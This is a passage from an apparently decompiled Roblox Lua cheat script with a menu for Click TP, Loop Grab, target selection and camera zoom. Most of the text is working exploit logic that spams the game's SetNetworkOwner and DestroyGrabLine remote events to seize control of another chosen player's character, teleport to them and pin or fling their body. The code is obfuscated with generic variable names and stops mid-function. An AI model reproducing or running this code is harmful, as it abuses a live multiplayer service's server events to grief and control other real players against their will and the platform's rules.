										Sound.SoundId = "rbxassetid://134881862056957"
										Sound.Volume = 1
										Sound.Parent = game:GetService("SoundService")
										Sound:Play()
										Sound.Ended:Once(function()
											Sound:Destroy()
										end)
										t2.value1:Notify("Cheater Sensor: " .. player.DisplayName, 5)

										if not t2.value8.SelectTargetCheck.Value then
											t2.value146 = player
											_G.UpdateHackerUI(player)
										end
									end

									v1093.TPCount = 0
								end
							else
								v1093.TPCount = 0
							end
						end

						v1093.LastPos = Position
						v1093.LastMoveTime = now
					else
						t2.value142[player] = {
							LastPos = HumanoidRootPart.Position,
							LastMoveTime = now,
							TPCount = 0
						}
					end
				end
			end
		end
	end

	local SelectTargetCheck = t2.value8.SelectTargetCheck

	if SelectTargetCheck then
		SelectTargetCheck = t2.value8.SelectTargetCheck.Value
	end

	if SelectTargetCheck then
		local value55 = t2.value55

		if value55 then
			value55 = t2.value55.Target
		end

		if value55 and t2.value146 ~= t2.value55.Target then
			t2.value146 = t2.value55.Target
			_G.UpdateHackerUI(t2.value146)
		end
	end

	local value146 = t2.value146

	if value146 then
		value146 = t2.value146.Parent
	end

	if value146 then
		local Character2 = t2.value146.Character
		local HumanoidRootPart

		if Character2 then
			HumanoidRootPart = Character2:FindFirstChild("HumanoidRootPart")
		else
			HumanoidRootPart = Character2
		end

		local Humanoid

		if Character2 then
			Humanoid = Character2:FindFirstChild("Humanoid")
		else
			Humanoid = Character2
		end

		local Head

		if Character2 then
			Head = Character2:FindFirstChild("Head")
		else
			Head = Character2
		end

		if Character2 then
			if Humanoid then
				Character2 = Humanoid.Health > 0
			else
				Character2 = Humanoid
			end
		end

		if not Character2 then
			t2.value150:SetText("Health: <font color=\'#FF0000\'>0%</font>")
			t2.value151:SetText("Status: <font color=\'#FF0000\'>Death</font>")
			t2.value152:SetText("Location: Unknown")
			t2.value155:SetText("Enemy\'s Owner : <font color=\'#00FF00\'>None</font>")

			return
		end

		t2.value150:SetText(string.format("Health: <font color=\'#00FF00\'>%d%%</font>", Humanoid.Health / Humanoid.MaxHealth * 100))

		local Ragdolled = Humanoid:FindFirstChild("Ragdolled")
		local v1109 = v1072(Humanoid.GetState(Humanoid))

		if Ragdolled then
			Ragdolled = Ragdolled.Value == true
		end

		t2.value151:SetText("Status: <font color=\'#00FF00\'>" .. (Ragdolled and "Ragdoll" or v1109) .. "</font>")

		if HumanoidRootPart then
			local value152 = t2.value152
			local format = string.format
			local X = HumanoidRootPart.Position.X
			local v1113 = math.floor(X)
			local Y = HumanoidRootPart.Position.Y

			value152:SetText(format("Location: %d, %d, %d", v1113, math.floor(Y), math.floor(HumanoidRootPart.Position.Z)))
		else
			t2.value152:SetText("Location: Unknown")
		end

		local v1115 = t2.value144[t2.value146.UserId]

		t2.value154:SetText("Packet Count: " .. (v1115 or 0))

		local s6 = "None"
		local s7 = "#00FF00"

		if not Head then
			t2.value155:SetText(string.format("Enemy\'s Owner : <font color=\'%s\'>%s</font>", s7, s6))

			return
		end

		local PartOwner = Head:FindFirstChild("PartOwner")
		local v1119

		if PartOwner then
			v1119 = PartOwner.Value ~= ""
		else
			v1119 = PartOwner
		end

		if not v1119 then
			t2.value155:SetText(string.format("Enemy\'s Owner : <font color=\'%s\'>%s</font>", s7, s6))

			return
		end

		local Value = PartOwner.Value
		local v1121 = tostring(Value)
		local v1122 = t2.value36:FindFirstChild(v1121)

		if v1122 then
			s6 = v1122.DisplayName or v1121
		else
			s6 = v1121
		end

		if v1121 == t2.value6.Name then
			s7 = "#00FF00"
		else
			s7 = "#FF0000"
		end

		t2.value155:SetText(string.format("Enemy\'s Owner : <font color=\'%s\'>%s</font>", s7, s6))
	else
		if not t2.value146 then
			return
		end

		t2.value146 = nil
		_G.UpdateHackerUI(nil)
	end
end

t1.value2:Connect(t1.value1)
t1.value2 = t2.value36.PlayerRemoving

function t1.value1(p74)
	t2.value142[p74] = nil
	t2.value143[p74] = nil

	if t2.value146 ~= p74 then
		return
	end

	_G.UpdateHackerUI(nil)
end

t1.value2:Connect(t1.value1)

local Keybinds = t28.Keybind:AddLeftGroupbox("Keybinds", "keyboard")

Keybinds:AddToggle("ClickTP", {
	Text = "Click TP - X",
	Default = false,
	Tooltip = "Press the X key and aim with the crosshair"
})
t2.value8.ClickTP:OnChanged(function()
	if t2.value8.ClickTP.Value then
		t2.value83()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Click TP ON (Press X)",
			Time = 1
		})
	else
		t2.value84()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Click TP OFF",
			Time = 1
		})
	end
end)
Keybinds:AddToggle("LoopGrab", {
	Text = "Loop Grab - F",
	Default = false,
	Tooltip = "If your opponent is within 20 studs/within your crosshair, press F to lock on."
})
t1.value2 = t2.value8.LoopGrab
t1.value2:OnChanged(function()
	t2.value89.Enabled = t2.value8.LoopGrab.Value

	if t2.value89.Enabled then
		t2.value93()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Loop Grab ON (Press F)",
			Time = 1
		})
	else
		t2.value94()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Loop Grab OFF",
			Time = 1
		})
	end
end)
Keybinds:AddToggle("CameraZoom", {
	Text = "Camera Zoom - Z",
	Default = false,
	Tooltip = "You can use it by pressing the Z key and rolling the mouse wheel"
})
t1.value2 = t2.value8.CameraZoom
t1.value2:OnChanged(function()
	t2.value85.Enabled = t2.value8.CameraZoom.Value

	if t2.value85.Enabled then
		t2.value88()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Camera Zoom ON (Press Z)",
			Time = 1
		})
	else
		t2.value87()
		t2.value1:Notify({
			Title = "Keybinds",
			Description = "Camera Zoom OFF",
			Time = 1
		})
	end
end)
t1.value1 = t28.Attack:AddLeftGroupbox("Loop Functions", "maximize")
t1.value2 = {}

for _, player in pairs(t2.value36:GetPlayers()) do
	if player ~= t2.value6 then
		local value2 = t1.value2
		local v1127 = "(" .. player.DisplayName .. ")" .. player.Name

		table.insert(value2, v1127)
	end
end

t1.value1:AddDropdown("SpamTarget", {
	Values = t1.value2,
	Default = 1,
	Multi = false,
	Text = "Select Target",
	Tooltip = "Select Target Player!"
})
t2.value7.SpamTarget:OnChanged(function()
	local Value = t2.value7.SpamTarget.Value
	local match = Value:match("%)(.+)$") or Value

	t2.value55.TargetName = match
	t2.value55.Target = t2.value36:FindFirstChild(match)
end)
t1.value1:AddLabel("Crosshair Select Target"):AddKeyPicker("CrosshairKey", {
	Default = "T",
	SyncToggleState = false,
	Mode = "Hold",
	Text = "Crosshair Select Target",
	NoUI = false
})
t2.value156 = t2.value4.InputBegan:Connect(function(input, gameProcessed)
	if gameProcessed then
		return
	end

	if input.KeyCode.Name ~= t2.value7.CrosshairKey.Value then
		return
	end

	local Target = t2.value9.Target
	local Model = Target and Target:FindFirstAncestorWhichIsA("Model")

	if not Model then
		return
	end

	local playerFromCharacter = t2.value36:GetPlayerFromCharacter(Model)
	local v1133

	if playerFromCharacter then
		v1133 = playerFromCharacter ~= t2.value6
	else
		v1133 = playerFromCharacter
	end

	if not v1133 then
		return
	end

	local v1134 = "(" .. playerFromCharacter.DisplayName .. ")" .. playerFromCharacter.Name

	t2.value7.SpamTarget:SetValue(v1134)

	local Sound = Instance.new("Sound")

	Sound.SoundId = "rbxassetid://15675059323"
	Sound.Volume = 0.5
	Sound.Parent = game:GetService("SoundService")
	Sound:Play()
	Sound.Ended:Once(function()
		Sound:Destroy()
	end)
	t2.value1:Notify({
		Title = "Target Locked",
		Description = playerFromCharacter.DisplayName .. " Target Selected!",
		Time = 2
	})
end)
t1.value1:AddDivider("Loop Functions")
t1.value1:AddSlider("SpamPosX", {
	Text = "Position X",
	Default = 0,
	Min = -43,
	Max = 43,
	Rounding = 0,
	Compact = false
})
t2.value7.SpamPosX:OnChanged(function()
	t2.value55.OffsetX = t2.value7.SpamPosX.Value
end)
t1.value1:AddSlider("SpamPosY", {
	Text = "Position Y",
	Default = -4,
	Min = -43,
	Max = 43,
	Rounding = 0,
	Compact = false
})
t2.value7.SpamPosY:OnChanged(function()
	t2.value55.OffsetY = t2.value7.SpamPosY.Value
end)
t1.value1:AddSlider("SpamPosZ", {
	Text = "Position Z",
	Default = 0,
	Min = -43,
	Max = 43,
	Rounding = 0,
	Compact = false
})
t2.value157 = {
	FetchTime = 0.5,
	RecoverTime = 0.3,
	SyncThreshold = 10,
	StuckCheckFrames = 60,
	ApproachThreshold = 0.5,
	RecoverCooldown = 120
}
t2.value158 = {
	Looping = false
}

function t1.value3(p75, _, p76)
	if p75 then
		p75.CFrame = p76
	end
end

t2.value159 = 0

function t2.value160(p77)
	local GrabEvents = t2.value2:FindFirstChild("GrabEvents")

	if GrabEvents then
		if p77 == "SetOwner" then
			return GrabEvents.FindFirstChild(GrabEvents, "SetNetworkOwner")
		elseif p77 == "DestroyGrab" then
			return GrabEvents.FindFirstChild(GrabEvents, "DestroyGrabLine")
		elseif p77 == "CreateGrab" then
			return GrabEvents.FindFirstChild(GrabEvents, "CreateGrabLine")
		else
			return nil
		end
	else
		return nil
	end
end

t2.value161 = t1.value3

function t2.value162(p78)
	local Position = p78.CFrame.Position
	local ipairs_ = ipairs
	local workspace_2 = workspace

	for _, child in ipairs_(workspace_2.GetChildren(workspace_2)) do
		local isBasePart

		if child.Name == "PlayerCharacterLocationDetector" then
			isBasePart = child:IsA("BasePart")
		else
			isBasePart = false
		end

		if isBasePart and (Position - child.CFrame.Position).Magnitude < 1 then
			return child
		end
	end

	return nil
end
function t2.value163()
	local v1143 = false
	local v1144 = false
	local connection = t2.value78.RenderStepped:Connect(function()
		if not (t2.value158.Looping and t2.value55.Target) then
			return
		end

		if v1144 or not v1143 then
			return
		end

		local Character = t2.value55.Target.Character

		if not Character then
			return
		end

		local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
		local Character2 = t2.value6.Character

		if Character2 then
			Character2 = Character2:FindFirstChild("HumanoidRootPart")
		end

		if not (HumanoidRootPart and Character2) then
			return
		end

		local v1149 = Character2.CFrame * CFrame.new(0, 18, 0)
		local cFrameNew = CFrame.new
		local Value = t2.value7.SpamPosX and t2.value7.SpamPosX.Value or 0
		local SpamPosY = t2.value7.SpamPosY

		if SpamPosY then
			SpamPosY = t2.value7.SpamPosY.Value
		end

		local v1153 = v1149 * cFrameNew(Value, SpamPosY or 0, t2.value7.SpamPosZ and t2.value7.SpamPosZ.Value or 0)

		t2.value161(HumanoidRootPart, Character, v1153)
	end)
	local v1154 = v1143
	local v1155 = false
	local v1156 = nil
	local v1157 = nil
	local huge = math.huge
	local n7 = 0
	local v1160 = false
	local n8 = 0

	while t2.value158.Looping do
		local Heartbeat = t2.value78.Heartbeat

		Heartbeat:Wait()

		if v1155 and not v1156 or not v1156.Parent then
			Heartbeat = false
			v1155 = false
			v1156 = nil
			v1143 = false
			v1144 = false
			v1154 = v1143
		end

		if not t2.value55.Target then
			t2.value158.Looping = false

			break
		end

		t2.value159 = t2.value159 + 1

		local Character = t2.value6.Character

		if Character then
			Character = Character:FindFirstChild("HumanoidRootPart")
		end

		local Target = t2.value55.Target
		local v1165

		if Target then
			v1165 = Target.Parent == nil
		else
			v1165 = Target
		end

		if v1165 then
			Target = t2.value36:FindFirstChild(Target.Name)

			if Target then
				t2.value55.Target = Target
			else
				Target = nil
			end
		end

		if Target then
			Target = Target.Character
		end

		local HumanoidRootPart

		if Target then
			HumanoidRootPart = Target:FindFirstChild("HumanoidRootPart")
		else
			HumanoidRootPart = Target
		end

		local Parent

		if Character then
			if HumanoidRootPart then
				Parent = Target.Parent
			else
				Parent = HumanoidRootPart
			end
		else
			Parent = Character
		end

		if Parent then
			local SetOwner = t2.value160("SetOwner")
			local DestroyGrab = t2.value160("DestroyGrab")

			t2.value160("CreateGrab")

			local t36 = {
				HumanoidRootPart,
				Target:FindFirstChild("Torso"),
				Target:FindFirstChild("UpperTorso"),
				Target.FindFirstChild(Target, "LowerTorso")
			}
			local t37 = {}

			if HumanoidRootPart then
				table.insert(t37, HumanoidRootPart)
			end

			local Torso = Target:FindFirstChild("Torso") or Target:FindFirstChild("UpperTorso")

			if Torso then
				table.insert(t37, Torso)
			end

			local v1173

			if v1157 == nil then
				v1173 = false
			else
				v1173 = v1157 ~= Target
			end

			if v1173 then
				v1143 = false
				v1144 = false
				huge = math.huge
				v1154 = v1143
				n8 = 0
				v1155 = false
				v1156 = nil
				v1160 = false
				n7 = 0
			end

			if n8 > 0 then
				n8 = n8 - 1
			end

			local huge2 = math.huge
			local Parent2

			if v1155 then
				if v1156 then
					Parent2 = v1156.Parent
				else
					Parent2 = v1156
				end
			else
				Parent2 = v1155
			end

			if Parent2 then
				huge2 = (Character.Position - v1156.CFrame.Position).Magnitude
			end

			local huge3 = math.huge
			local Parent3

			if v1155 then
				if v1156 then
					Parent3 = v1156.Parent
				else
					Parent3 = v1156
				end
			else
				Parent3 = v1155
			end

			if Parent3 then
				huge3 = (HumanoidRootPart.Position - v1156.CFrame.Position).Magnitude
			end

			local v1178 = false
			local v1179

			if v1155 then
				v1179 = huge3 ~= math.huge
			else
				v1179 = v1155
			end

			if v1179 then
				if n8 > 0 then
					n7 = 0
				else
					n7 = huge - huge3 > t2.value157.ApproachThreshold and 0 or n7 + 1

					if t2.value157.StuckCheckFrames <= n7 then
						v1178 = true
					end
				end

				huge = huge3
			end

			local v1180

			if not v1155 and v1154 then
				v1180 = t2.value162(HumanoidRootPart)

				if v1180 then
					huge = math.huge
					v1155 = true
					n7 = 0
				else
					v1180 = v1156
				end
			else
				v1180 = v1156
			end

			local v1181 = not v1160

			if v1181 then
				v1181 = not v1154

				if v1181 then
					v1181 = not v1144 and SetOwner
				end
			end

			if v1181 then
				v1160 = true
				v1144 = true

				local CFrame_ = Character.CFrame

				v1156 = t2.value162(HumanoidRootPart)

				if v1156 then
					v1155 = true
				else
					v1156 = v1180
				end

				local v1183 = (Character.Position - HumanoidRootPart.Position).Magnitude <= 20
				local now = tick()

				v1157 = Target

				while tick() - now < t2.value157.FetchTime and t2.value158.Looping do
					if v1183 then
						local v1185 = Character.CFrame * CFrame.new(0, 18, 0)
						local cFrameNew = CFrame.new
						local SpamPosX = t2.value7.SpamPosX

						if SpamPosX then
							SpamPosX = t2.value7.SpamPosX.Value
						end

						local v1188 = SpamPosX or 0
						local SpamPosY = t2.value7.SpamPosY

						if SpamPosY then
							SpamPosY = t2.value7.SpamPosY.Value
						end

						local v1190 = v1185 * cFrameNew(v1188, SpamPosY or 0, t2.value7.SpamPosZ and t2.value7.SpamPosZ.Value or 0)

						t2.value161(HumanoidRootPart, Target, v1190)
					else
						Character.CFrame = HumanoidRootPart.CFrame
					end

					for _, v in pairs(t37) do
						if v then
							SetOwner.FireServer(SetOwner, v, v.CFrame)
						end
					end

					t2.value78.Heartbeat:Wait()
				end

				if not v1183 then
					Character.CFrame = CFrame_
				end

				v1143 = true
				v1144 = false
				n8 = t2.value157.RecoverCooldown
				v1154 = v1143
				huge = math.huge
				n7 = 0
			else
				v1157 = Target
				v1156 = v1180
			end

			local v1193 = v1155 and (huge2 > 25 and not v1144)

			if v1193 then
				v1193 = n8 <= 0
			end

			if v1193 then
				v1144 = true
				v1143 = false

				local CFrame_ = Character.CFrame

				Character.CFrame = v1156.CFrame

				local now = tick()

				while tick() - now < t2.value157.RecoverTime and t2.value158.Looping do
					Character.CFrame = v1156.CFrame

					for _, v in pairs(t37) do
						if v then
							SetOwner:FireServer(v, v.CFrame)
						end
					end

					t2.value78.Heartbeat:Wait()
				end

				Character.CFrame = CFrame_
				v1143 = true
				v1144 = false
				n8 = t2.value157.RecoverCooldown
				v1154 = v1143
				n7 = 0
			end

			local v1198

			if v1155 then
				v1198 = huge2 <= 25

				if v1198 then
					v1198 = t2.value157.SyncThreshold < huge3

					if v1198 then
						v1198 = v1178 and not v1144

						if v1198 then
							if n8 <= 0 then
								v1198 = v1154
							else
								v1198 = false
							end
						end
					end
				end
			else
				v1198 = v1155
			end

			if v1198 then
				v1144 = true

				local CFrame_ = Character.CFrame

				Character.CFrame = v1156.CFrame

				local now = tick()

				while tick() - now < t2.value157.RecoverTime and t2.value158.Looping do
					Character.CFrame = v1156.CFrame

					for _, v in pairs(t37) do
						if v then
							SetOwner:FireServer(v, v.CFrame)
						end
					end

					t2.value78.Heartbeat:Wait()
				end

				Character.CFrame = CFrame_
				v1144 = false
				n8 = t2.value157.RecoverCooldown
				n7 = 0
			end

			local v1203 = not v1144

			if v1203 then
				if v1154 then
					v1203 = SetOwner and DestroyGrab
				end
			end

			if v1203 then
				local v1204 = Character.CFrame * CFrame.new(0, 18, 0)
				local cFrameNew = CFrame.new
				local Value = t2.value7.SpamPosX and t2.value7.SpamPosX.Value or 0
				local SpamPosY = t2.value7.SpamPosY

				if SpamPosY then
					SpamPosY = t2.value7.SpamPosY.Value
				end

				local v1208 = v1204 * cFrameNew(Value, SpamPosY or 0, t2.value7.SpamPosZ and t2.value7.SpamPosZ.Value or 0)

				if #t37 >= 2 then
					local v1209 = t2.value159 % 3

					if v1209 == 1 then
						SetOwner:FireServer(t37[1], t37[1].CFrame)
						DestroyGrab:FireServer(t37[1])
					elseif v1209 == 2 then
						SetOwner:FireServer(t37[1], t37[1].CFrame)
						SetOwner:FireServer(t37[1], t37[1].CFrame)
						DestroyGrab:FireServer(t37[1])
						DestroyGrab:FireServer(t37[1])
						DestroyGrab:FireServer(t37[1])
					else
						SetOwner:FireServer(t37[1], t37[1].CFrame)
						DestroyGrab:FireServer(t37[1])
						DestroyGrab:FireServer(t37[1])
					end
				elseif #t37 == 1 then
					local v1210 = t2.value159 % 3

					if v1210 == 1 then
						SetOwner:FireServer(t37[1], t37[1].CFrame)
					elseif v1210 == 2 then
						DestroyGrab:FireServer(t37[1])
						SetOwner:FireServer(t37[1], t37[1].CFrame)
					else
						DestroyGrab:FireServer(t37[1])
					end
				end

				for _, v in pairs(t36) do
					if v then
						local v1213 = v1208.Position - v.Position

						if v1213.Magnitude > 0.5 then
							v.AssemblyLinearVelocity = v1213.Unit * 100
						else
							v.AssemblyLinearVelocity = Vector3.new(0, 0.1, 0)
						end

						v.AssemblyAngularVelocity = Vector3.new(0, 10, 0)
					end
				end
			end
		else
			v1143 = false
			v1154 = v1143
			v1155 = false
			v1156 = nil
			v1157 = nil
			v1160 = false
			n8 = 0
		end
	end

	if not connection then
		return
	end

	connection:Disconnect()
end

local Players = game:GetService("Players")

t1.value3 = game:GetService("ReplicatedStorage")
t2.value164 = t1.value3
t1.value3 = game:GetService("RunService")
t2.value165 = t1.value3
t1.value3 = Players.LocalPlayer
t2.value166 = t1.value3
t1.value3 = workspace

local Name = t2.value166.Name

t2.value167 = t1.value3:WaitForChild(Name .. "SpawnedInToys")
t2.value168 = workspace:WaitForChild("PlotItems"):WaitForChild("PlayersInPlots")
t2.value169 = {}
t2.value170 = {}
t2.value171 = false
Vector3.new(0, 20, 0)
t2.value172 = false
t2.value173 = {}
t2.value174 = {}
t2.value175 = {
	FetchTime = 0.5,
	RecoverTime = 0.3,
	SyncThreshold = 10,
	StuckCheckFrames = 60,
	ApproachThreshold = 0.5,
	RecoverCooldown = 120
}

local function v1216(p79)
	local Character = p79.Character
	local Torso = Character:FindFirstChild("Torso")
	local Character2 = t2.value166.Character

	if Character2 then
		Character2 = Character2:FindFirstChild("HumanoidRootPart")
	end

	local networkPing, v1221

	if Character then
	elseif Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v1221 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v1221) * Torso.CFrame.Rotation

		return true
	else
		return false
	end

	Character = Torso and Character2

	if Character then
		networkPing = game:GetService("Players").LocalPlayer:GetNetworkPing()
		v1221 = Torso.Position + Torso.Velocity * (networkPing + 0.15)
		Character2.CFrame = CFrame.new(v1221) * Torso.CFrame.Rotation

		return true
	else
		return false
	end
end

function t2.value176(p80)
	if p80 then
		local Character = p80.Character

		if Character then
			return Character, Character:FindFirstChild("HumanoidRootPart"), Character:FindFirstChild("Head")
		else
			return nil
		end
	else
		return nil
	end
end
function t2.value177(p81)
	local Position = p81.CFrame.Position
	local ipairs_ = ipairs
	local workspace_2 = workspace

	for _, child in ipairs_(workspace_2.GetChildren(workspace_2)) do
		local isBasePart

		if child.Name == "PlayerCharacterLocationDetector" then
			isBasePart = child:IsA("BasePart")
		else
			isBasePart = false
		end

		if isBasePart and (Position - child.CFrame.Position).Magnitude < 1 then
			return child
		end
	end

	return nil
end
function t2.value178()
	local t38 = {
		value1 = {},
		value2 = {},
		value3 = {},
		value4 = {},
		value5 = {},
		value6 = {},
		value7 = function(p82)
			if not p82 then
				return
			end

			while true do
				if not t2.value172 then
					return
				end

				if not p82.Parent then
					break
				end

				local Character = p82.Character
				local v1231 = Character

				while t2.value172 and not Character or not Character:FindFirstChild("Humanoid") do
					if not p82.Parent then
						return
					end

					task.wait(0.5)
					Character = p82.Character
					v1231 = Character
				end

				local Humanoid

				if Character then
					Humanoid = Character:FindFirstChild("Humanoid")
				end

				if Humanoid then
					if not v_u_1335.value6[p82] then
						local Character2 = t2.value166.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						if Character2 then
							v_u_1335.value6[p82] = Character2.CFrame
						end
					end

					while true do
						local value172 = t2.value172 and Humanoid

						if value172 then
							value172 = Humanoid.Health <= 0
						end

						if not value172 then
							break
						end

						if not p82.Parent then
							return
						end

						if v_u_1335.value5[p82] then
							v_u_1335.value5[p82]:Destroy()
							v_u_1335.value5[p82] = nil
						end

						local Character2 = t2.value166.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						local v1236

						if Character2 then
							v1236 = v_u_1335.value6[p82]
						else
							v1236 = Character2
						end

						if v1236 then
							Character2.CFrame = v_u_1335.value6[p82]
						end

						if v_u_1335.value3[p82] then
							v_u_1335.value3[p82]:Disconnect()
							v_u_1335.value3[p82] = nil
						end

						if v_u_1335.value4[p82] then
							task.cancel(v_u_1335.value4[p82])
							v_u_1335.value4[p82] = nil
						end

						task.wait(0.5)
						Character = p82.Character

						if Character then
							Humanoid = Character:FindFirstChild("Humanoid")
						end
					end

					local _, v1238, v1239 = t2.value176(p82)

					if v1238 and v1239 then
						local Character2 = t2.value166.Character

						if Character2 then
							Character2 = Character2:FindFirstChild("HumanoidRootPart")
						end

						if Character2 then
							local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
							local Torso = Character:FindFirstChild("Torso")

							if HumanoidRootPart then
								local v1243 = (Character2.Position - HumanoidRootPart.Position).Magnitude <= 20
								local v1244 = not v1243
								local u1245 = nil
								local v1246

								if v1243 then
									v1246 = false
								else
									task.spawn(function()
										while true do
											local value172 = v1244

											if value172 then
												value172 = t2.value172
											end

											if not (value172 and p82.Parent) then
												return
											end

											local v1248, v1249 = v1216(p82)

											if v1248 and v1249 then
												u1245 = v1249
											end

											task.wait()
										end
									end)
									v1246 = false
								end

								while t2.value172 do
									if not Character.Parent or (not Humanoid or Humanoid.Health <= 0) then
										v1246 = true

										local Character3 = t2.value166.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											local v1251 = v_u_1335.value6[p82]
										end

										if v1279 then
											Character3.CFrame = v_u_1335.value6[p82]
										end

										break
									end

									t2.value164.GrabEvents.SetNetworkOwner:FireServer(v1239, v1239.CFrame)

									local PartOwner = v1239:FindFirstChild("PartOwner")
									local isStringValue = PartOwner and PartOwner:IsA("StringValue")

									if isStringValue then
										isStringValue = PartOwner.Value == t2.value166.Name
									end

									if isStringValue then
										break
									end

									task.wait(0.05)
								end

								if not v1246 then
									if u1245 then
										local Character3 = t2.value166.Character

										if Character3 then
											Character3 = t2.value166.Character:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											t2.value166.Character.HumanoidRootPart.CFrame = u1245
										end
									elseif v_u_1335.value6[p82] then
										local _ = v_u_1335.value6[p82]
										local v1256 = v_u_1335.value6[p82]
										local Character3 = t2.value166.Character

										if Character3 then
											Character3 = t2.value166.Character:FindFirstChild("HumanoidRootPart")
										end

										if Character3 then
											t2.value166.Character.HumanoidRootPart.CFrame = v1256
										end
									end

									if v_u_1335.value4[p82] then
										task.cancel(v_u_1335.value4[p82])
										v_u_1335.value4[p82] = nil
									end

									if not v_u_1335.value5[p82] then
										local StringValue = Instance.new("StringValue")

										StringValue.Name = "OwnerKickRagdoll"
										StringValue.Parent = v1239
										v_u_1335.value5[p82] = StringValue
									end

									if v_u_1335.value3[p82] then
										v_u_1335.value3[p82]:Disconnect()
										v_u_1335.value3[p82] = nil
									end

									local huge = math.huge
									local n9 = 0
									local n10 = 0
									local v1262 = false
									local v1263 = t2.value177(HumanoidRootPart)
									local v1264

									if v1263 then
										v1264 = true
									else
										v1264 = false
										v1263 = nil
									end

									local n11 = 0
									local connection = t2.value165.RenderStepped:Connect(function()
										if not (t2.value172 and HumanoidRootPart) or (not HumanoidRootPart.Parent or v1262) then
											return
										end

										local Character3 = t2.value166.Character

										if Character3 then
											Character3 = Character3:FindFirstChild("HumanoidRootPart")
										end

										local Parent = Character3 and Character

										if Parent then
											Parent = Character.Parent
										end

										if not Parent then
											return
										end

										local Value = t2.value7.SpamPosX and t2.value7.SpamPosX.Value or 0
										local Value2 = t2.value7.SpamPosY and t2.value7.SpamPosY.Value or -4
										local Value3 = t2.value7.SpamPosZ and t2.value7.SpamPosZ.Value or 0
										local cFrame2 = Character3.CFrame * CFrame.new(0, 19, 0) * CFrame.new(Value, Value2, Value3)

										HumanoidRootPart.CFrame = cFrame2

										if Torso then
											Torso.CFrame = cFrame2
										end

										local v1273 = Character

										for _, descendant in pairs(v1273.GetDescendants(v1273)) do
											if descendant:IsA("BasePart") then
												descendant.AssemblyLinearVelocity = Vector3.zero
												descendant.AssemblyAngularVelocity = Vector3.zero
											end
										end
									end)

									v_u_1335.value3[p82] = t2.value165.Heartbeat:Connect(function()
										n11 = n11 + 1

										if not t2.value172 or (not Character or (not Character.Parent or (not HumanoidRootPart or (not (HumanoidRootPart.Parent and Humanoid) or Humanoid.Health <= 0)))) then
											if v_u_1335.value3[p82] then
												local v1276 = p82

												v_u_1335.value3[v1276]:Disconnect()
												v_u_1335.value3[p82] = nil
												t2.value173[p82] = nil
											end

											if connection then
												connection:Disconnect()
												connection = nil
											end

											if v_u_1335.value4[p82] then
												task.cancel(v_u_1335.value4[p82])
												v_u_1335.value4[p82] = nil
											end

											if v_u_1335.value5[p82] then
												local v1277 = p82

												v_u_1335.value5[v1277]:Destroy()
												v_u_1335.value5[p82] = nil
											end

											if Torso then
												Torso.Anchored = false
											end

											local Character3 = t2.value166.Character

											if Character3 then
												Character3 = Character3:FindFirstChild("HumanoidRootPart")
											end

											local v1280

											if Character3 then
												v1280 = v_u_1335.value6[p82]
											else
												v1280 = Character3
											end

											if not v1280 then
												return
											end

											Character3.CFrame = v_u_1335.value6[p82]
										else
											if v1262 then
												return
											end

											local v1281 = n11 % 4

											if v1281 == 0 then
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
											elseif v1281 == 1 then
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
											elseif v1281 == 2 then
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value164.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
											else
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
												t2.value164.GrabEvents.SetNetworkOwner:FireServer(HumanoidRootPart, CFrame.lookAt(Character2.Position, HumanoidRootPart.Position))
											end

											local Parent = HumanoidRootPart.Parent

											if Parent then
												Parent = HumanoidRootPart.Parent:FindFirstChild("Head")
											end

											if Parent then
												Parent = Parent:FindFirstChild("PartOwner")
											end

											local SpamPosX, v1283, SpamPosY, v1285, SpamPosZ, cFrame2

											if not Parent then
												if t2.value172 then
													SpamPosX = t2.value7.SpamPosX

													if SpamPosX then
														SpamPosX = t2.value7.SpamPosX.Value
													end

													v1283 = SpamPosX or 0
													SpamPosY = t2.value7.SpamPosY

													if SpamPosY then
														SpamPosY = t2.value7.SpamPosY.Value
													end

													v1285 = SpamPosY or -4
													SpamPosZ = t2.value7.SpamPosZ

													if SpamPosZ then
														SpamPosZ = t2.value7.SpamPosZ.Value
													end

													cFrame2 = Character2.CFrame * CFrame.new(0, 19, 0) * CFrame.new(v1283, v1285, SpamPosZ or 0)
												else
													cFrame2 = nil
												end

												HumanoidRootPart.CFrame = cFrame2

												return
											end

											t2.value164.GrabEvents.DestroyGrabLine:FireServer(HumanoidRootPart)

											if t2.value172 then
												SpamPosX = t2.value7.SpamPosX

												if SpamPosX then
													SpamPosX = t2.value7.SpamPosX.Value
												end

												v1283 = SpamPosX or 0
												SpamPosY = t2.value7.SpamPosY

												if SpamPosY then
													SpamPosY = t2.value7.SpamPosY.Value
												end

												v1285 = SpamPosY or -4
												SpamPosZ = t2.value7.SpamPosZ

												if SpamPosZ then
													SpamPosZ = t2.value7.SpamPosZ.Value
												end

